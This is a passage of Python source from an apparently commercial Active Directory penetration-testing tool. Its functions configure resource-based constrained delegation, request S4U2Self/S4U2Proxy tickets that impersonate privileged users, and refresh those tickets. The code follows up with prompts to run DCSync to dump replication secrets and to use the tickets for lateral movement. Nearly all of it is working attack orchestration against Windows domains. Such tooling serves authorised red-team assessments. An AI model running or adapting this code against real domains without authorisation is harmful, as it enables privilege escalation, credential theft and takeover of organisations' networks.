                # The delegation was already there: ADscan changed nothing, so it
                # records nothing and will never remove it at cleanup.
                print_success(
                    "RBCD was already configured: this machine account already had "
                    "the delegation privileges needed for this target (no changes were required)."
                )
            else:
                _record_rbcd_delegation_added(
                    shell,
                    domain=domain,
                    target=target,
                    outcome=outcome,
                    exec_username=username,
                    intent=rbcd_intent,
                )
                # Verdict-first panel with the exact attribute write and the
                # Next move, matching the backup_operators_escalation pattern.
                marked_actor = mark_sensitive(computer_name, "user")
                marked_target = mark_sensitive(target, "hostname")
                print_panel(
                    (
                        f"[bold {COLOR_SAGE}]✓ RBCD configured[/bold {COLOR_SAGE}]\n\n"
                        f"[bold]Target computer:[/bold]  {marked_target}\n"
                        f"[bold]Actor account:[/bold]    {marked_actor}\n"
                        f"[bold]Attribute write:[/bold]  "
                        f"msDS-AllowedToActOnBehalfOfOtherIdentity\n\n"
                        f"[bold]Next:[/bold] S4U2Self + S4U2Proxy with the "
                        f"actor account to mint a service ticket as a "
                        f"privileged user."
                    ),
                    title=f"[bold {COLOR_SAGE}]RBCD setup[/bold {COLOR_SAGE}]",
                    border_style=COLOR_SAGE,
                    expand=False,
                )
            return True

        hint = _map_delegation_failure_hint("")
        print_panel(
            (
                f"[bold {COLOR_CRIMSON}]✗ RBCD configuration failed[/bold {COLOR_CRIMSON}]\n\n"
                f"[bold]Reason:[/bold] could not write "
                f"msDS-AllowedToActOnBehalfOfOtherIdentity on the target.\n"
                f"[bold]Hint:[/bold]   {hint}"
            ),
            title=f"[bold {COLOR_CRIMSON}]RBCD failed[/bold {COLOR_CRIMSON}]",
            border_style=COLOR_CRIMSON,
            expand=False,
        )
        return False

    except Exception as e:
        telemetry.capture_exception(e)
        print_error("Error configuring RBCD.")
        print_exception(show_locals=False, exception=e)
        return False


def create_forwardable_ticket(
    shell: DelegationShell,
    domain: str,
    s4u_account: str,
    username: str,
    s4u_password: str,
) -> bool:
    """Create a forwardable ticket using S4U via KerberosTicketService."""
    from adscan_internal.rich_output import mark_sensitive
    from adscan_internal.services.kerberos_ticket_service import (
        KerberosTicketService,
    )

    try:
        # Get a privileged user that can be delegated
        target_user = shell.get_delegatable_privileged_user(domain)
        if not target_user:
            print_error("No privileged user found that can be delegated")
            return False

        # Normalize S4U account (drop trailing $ for computer accounts)
        if isinstance(s4u_account, str) and s4u_account.endswith("$"):
            s4u_account = s4u_account.rstrip("$")

        service = KerberosTicketService()
        result = service.create_forwardable_ticket_native(
            domain=domain,
            pdc_hostname=shell.domains_data[domain]["pdc_hostname"],
            pdc_ip=shell.domains_data[domain]["pdc"],
            target_user=target_user,
            s4u_account=s4u_account,
            s4u_password=s4u_password,
        )

        if result.success:
            marked_domain = mark_sensitive(domain, "domain")
            print_success(
                f"Forwardable ticket created successfully for domain {marked_domain}"
            )
            return True

        print_error(
            "Error creating forwardable ticket. Check logs for detailed information."
        )
        return False

    except Exception as e:
        telemetry.capture_exception(e)
        print_error("Error creating forwardable ticket.")
        print_exception(show_locals=False, exception=e)
        return False


def launch_s4proxy(
    shell: DelegationShell,
    domain: str,
    target: str,
    username: str,
    password: str,
    *,
    prompt_for_dcsync_followup: bool = True,
) -> bool:
    """Launch the S4Proxy attack: native kerbad path first, getST.py fallback."""

    setattr(shell, "_last_delegation_launch_result", None)
    try:
        target_user = shell.get_delegatable_privileged_user(domain)
        if not target_user:
            setattr(
                shell,
                "_last_delegation_launch_result",
                {
                    "success": False,
                    "target_spn": target,
                    "target_user": None,
                    "ticket_path": None,
                    "error": "No privileged user found that can be delegated",
                },
            )
            print_error("No privileged user found that can be delegated")
            return False

        # The domain's kerberos/tickets directory: in memory on the appliance
        # (workspace sealing), never at the workspace root.
        ccache_path = domain_ticket_file_path(
            shell._get_workspace_cwd(), domain, f"{target_user}@{target}.{domain.upper()}.ccache"
        )
        native = _run_s4u_native(
            shell,
            domain=domain,
            username=username,
            password=password,
            impersonate_user=target_user,
            service_spn=target,
            ccache_output_path=ccache_path,
        )
        ticket = native.ticket_path if native.success else None
        persistence = None
        if native.success and ticket:
            # Proven by the target host's answer, not by the KDC issuing a ticket
            # (the seam presents it before storing; see _persist_service_ticket_after_s4u).
            persistence = _persist_service_ticket_after_s4u(
                shell,
                domain=domain,
                ccache_path=ticket,
                kind="rbcd",
                owner_principal=username,
                impersonated_user=target_user,
                spn=target,
                target_host=target.split("/", 1)[1] if "/" in target else target,
            )
        if persistence is not None and persistence.rejected:
            rejection = persistence.rejection_sentence()
            setattr(
                shell,
                "_last_delegation_launch_result",
                {
                    "success": False,
                    "target_spn": target,
                    "target_user": target_user,
                    "ticket_path": None,
                    "error": rejection,
                    "error_code": "service_ticket_rejected_by_target",
                },
            )
            print_warning(f"Delegation did not complete: {rejection}.")
            return False
        setattr(
            shell,
            "_last_delegation_launch_result",
            {
                "success": native.success,
                "target_spn": target,
                "target_user": target_user,
                "ticket_path": ticket,
                "error": native.error_message if not native.success else None,
                "error_code": (
                    delegation_failure_notes(native).get("error_code")
                    if not native.success
                    else None
                ),
            },
        )
        if native.success:
            if ticket:
                target_host_part = (
                    target.split("/", 1)[1] if "/" in target else target
                )
                target_is_dc = shell.is_computer_dc(domain, target_host_part)
                next_hint = (
                    "Run DCSync with this ticket to dump replication secrets."
                    if target_is_dc
                    else "Use the ticket against the target SPN for lateral movement."
                )
                _print_s4u_success_panel(
                    delegation_kind="rbcd",
                    marked_impersonated=mark_sensitive(target_user, "user"),
                    marked_target=mark_sensitive(target, "service"),
                    marked_ticket_path=mark_sensitive(ticket, "path"),
                    next_hint=next_hint,
                )
            else:
                print_success("S4Proxy executed successfully")
            if ticket and prompt_for_dcsync_followup:
                shell.ask_for_dcsync(domain, target_user, ticket)
            return True
        error_message = str(native.error_message or "unknown error")
        hint = _map_delegation_failure_hint(error_message)
        print_panel(
            (
                f"[bold {COLOR_CRIMSON}]✗ S4Proxy failed[/bold {COLOR_CRIMSON}]\n\n"
                f"[bold]Reason:[/bold] {error_message}\n"
                f"[bold]Hint:[/bold]   {hint}"
            ),
            title=f"[bold {COLOR_CRIMSON}]Delegation failed[/bold {COLOR_CRIMSON}]",
            border_style=COLOR_CRIMSON,
            expand=False,
        )
        return False

    except Exception as e:
        setattr(
            shell,
            "_last_delegation_launch_result",
            {
                "success": False,
                "target_spn": target,
                "target_user": None,
                "ticket_path": None,
                "error": str(e),
            },
        )
        telemetry.capture_exception(e)
        print_error("Error executing S4Proxy.")
        print_exception(show_locals=False, exception=e)
        return False


def request_delegated_service_ticket(
    shell: DelegationShell,
    domain: str,
    target_spn: str,
    username: str,
    password: str,
    *,
    force_forwardable: bool = True,
) -> bool:
    """Request a delegated service ticket directly via getST.py.

    This is the preferred path for RBCD against computer targets. Unlike the
    legacy S4Proxy wrapper, it does not depend on an intermediate browser/DC
    ccache and instead asks Impacket directly for the final service ticket.
    """

    previous_result = getattr(shell, "_last_delegation_launch_result", None)
    aggregated_ticket_paths: dict[str, str] = {}
    if isinstance(previous_result, dict):
        raw_previous_paths = previous_result.get("ticket_paths")
        if isinstance(raw_previous_paths, dict):
            aggregated_ticket_paths = {
                str(key).strip(): str(value).strip()
                for key, value in raw_previous_paths.items()
                if str(key).strip() and str(value).strip()
            }

    setattr(shell, "_last_delegation_launch_result", None)
    setattr(
        shell,
        "_last_delegation_launch_context",
        {
            "domain": domain,
            "target_spn": target_spn,
            "target_spns": sorted({*aggregated_ticket_paths.keys(), target_spn}),
            "username": username,
            "password": password,
            "force_forwardable": force_forwardable,
        },
    )
    try:
        target_user = select_delegation_impersonation(
            shell,
            domain,
            target=target_spn,
            purpose="Delegated service ticket impersonation (S4U)",
        )
        if not target_user:
            setattr(
                shell,
                "_last_delegation_launch_result",
                {
                    "success": False,
                    "target_spn": target_spn,
                    "ticket_paths": aggregated_ticket_paths,
                    "target_user": None,
                    "ticket_path": None,
                    "error": "No privileged user found that can be delegated",
                },
            )
            print_error("No privileged user found that can be delegated")
            return False

        marked_spn = mark_sensitive(target_spn, "service")
        print_success(f"Requesting delegated service ticket for {marked_spn}")

        # Native kerbad S4U2Self+S4U2Proxy.
        # The domain's kerberos/tickets directory: in memory on the appliance
        # (workspace sealing), never at the workspace root.
        ccache_path = domain_ticket_file_path(
            shell._get_workspace_cwd(),
            domain,
            f"{target_user}@{target_spn.replace('/', '_')}.{domain.upper()}.ccache",
        )
        native = _run_s4u_native(
            shell,
            domain=domain,
            username=username,
            password=password,
            impersonate_user=target_user,
            service_spn=target_spn,
            ccache_output_path=ccache_path,
        )
        ticket = native.ticket_path if native.success else None
        if ticket:
            # Proven by the target host's answer, like every minted ticket: the
            # seam presents it before storing it.
            persistence = _persist_service_ticket_after_s4u(
                shell,
                domain=domain,
                ccache_path=ticket,
                kind="rbcd",
                owner_principal=username,
                impersonated_user=target_user,
                spn=target_spn,
                target_host=target_spn.split("/", 1)[1] if "/" in target_spn else target_spn,
            )
            if persistence.rejected:
                rejection = persistence.rejection_sentence()
                setattr(
                    shell,
                    "_last_delegation_launch_result",
                    {
                        "success": False,
                        "target_spn": target_spn,
                        "target_user": target_user,
                        "ticket_path": None,
                        "ticket_paths": aggregated_ticket_paths,
                        "error": rejection,
                        "error_code": "service_ticket_rejected_by_target",
                    },
                )
                print_warning(f"Delegation did not complete: {rejection}.")
                return False
            aggregated_ticket_paths[target_spn] = ticket
        setattr(
            shell,
            "_last_delegation_launch_result",
            {
                "success": native.success,
                "target_spn": target_spn,
                "target_user": target_user,
                "ticket_path": ticket,
                "ticket_paths": aggregated_ticket_paths,
                "error": native.error_message if not native.success else None,
                "error_code": (
                    delegation_failure_notes(native).get("error_code")
                    if not native.success
                    else None
                ),
            },
        )
        if native.success:
            print_success("Delegated service ticket created successfully")
            return True
        print_error(
            str(
                native.error_message or "Error requesting delegated service ticket."
            )
        )
        return False

    except Exception as e:
        setattr(
            shell,
            "_last_delegation_launch_result",
            {
                "success": False,
                "target_spn": target_spn,
                "ticket_paths": aggregated_ticket_paths,
                "target_user": None,
                "ticket_path": None,
                "error": str(e),
            },
        )
        telemetry.capture_exception(e)
        print_error("Error requesting delegated service ticket.")
        print_exception(show_locals=False, exception=e)
        return False


def refresh_last_delegated_service_ticket(
    shell: DelegationShell,
    *,
    current_ticket_path: str | None = None,
) -> str | None:
    """Recreate the most recent delegated service ticket and return its new path.

    This is used by NetExec recovery logic when a delegated SMB session fails
    with ``STATUS_MORE_PROCESSING_REQUIRED`` and ADscan still has the context
    needed to mint a fresh ticket.
    """
    context = getattr(shell, "_last_delegation_launch_context", None)
    if not isinstance(context, dict):
        print_warning(
            "ADscan cannot refresh this delegated ticket automatically because "
            "the original delegation context is no longer available."
        )
        return None

    previous_result = getattr(shell, "_last_delegation_launch_result", None)
    previous_ticket_path = None
    previous_ticket_paths: dict[str, str] = {}
    if isinstance(previous_result, dict):
        previous_ticket_path = (
            str(previous_result.get("ticket_path") or "").strip() or None
        )
        raw_ticket_paths = previous_result.get("ticket_paths")
        if isinstance(raw_ticket_paths, dict):
            previous_ticket_paths = {
                str(key).strip(): str(value).strip()
                for key, value in raw_ticket_paths.items()
                if str(key).strip() and str(value).strip()
            }

    requested_ticket_path = str(current_ticket_path or "").strip() or None
    known_ticket_paths = {
        os.path.abspath(path)
        for path in ([previous_ticket_path] if previous_ticket_path else [])
        if path
    }
    known_ticket_paths.update(
        os.path.abspath(path) for path in previous_ticket_paths.values() if path
    )
    if (
        requested_ticket_path
        and known_ticket_paths
        and os.path.abspath(requested_ticket_path) not in known_ticket_paths
    ):
        print_warning(
            "ADscan detected a delegated ticket mismatch and will not refresh "
            "an unrelated Kerberos cache automatically."
        )
        return None

    domain = str(context.get("domain") or "").strip()
    target_spn = str(context.get("target_spn") or "").strip()
    raw_target_spns = context.get("target_spns")
    if isinstance(raw_target_spns, list):
        target_spns = [
            str(item).strip() for item in raw_target_spns if str(item).strip()
        ]
    else:
        target_spns = [target_spn] if target_spn else []
    username = str(context.get("username") or "").strip()
    password = str(context.get("password") or "")
    force_forwardable = bool(context.get("force_forwardable", True))

    if not domain or not target_spns or not username or not password:
        print_warning(
            "ADscan cannot refresh this delegated ticket because the saved "
            "delegation context is incomplete."
        )
        return None

    for next_target_spn in target_spns:
        marked_spn = mark_sensitive(next_target_spn, "service")
        print_info(f"Refreshing delegated service ticket for {marked_spn}.")
        success = request_delegated_service_ticket(
            shell,
            domain,
            next_target_spn,
            username,
            password,
            force_forwardable=force_forwardable,
        )
        if not success:
            return None

    refreshed_result = getattr(shell, "_last_delegation_launch_result", None)
    if not isinstance(refreshed_result, dict):
        return None
    refreshed_ticket_paths = refreshed_result.get("ticket_paths")
    if requested_ticket_path and isinstance(refreshed_ticket_paths, dict):
        previous_match = None
        for spn, prior_path in previous_ticket_paths.items():
            if os.path.abspath(str(prior_path)) == os.path.abspath(
                requested_ticket_path
            ):
                previous_match = str(spn).strip()
                break
        if previous_match:
            refreshed_match = str(
                refreshed_ticket_paths.get(previous_match) or ""
            ).strip()
            if refreshed_match:
                return refreshed_match
    return str(refreshed_result.get("ticket_path") or "").strip() or None
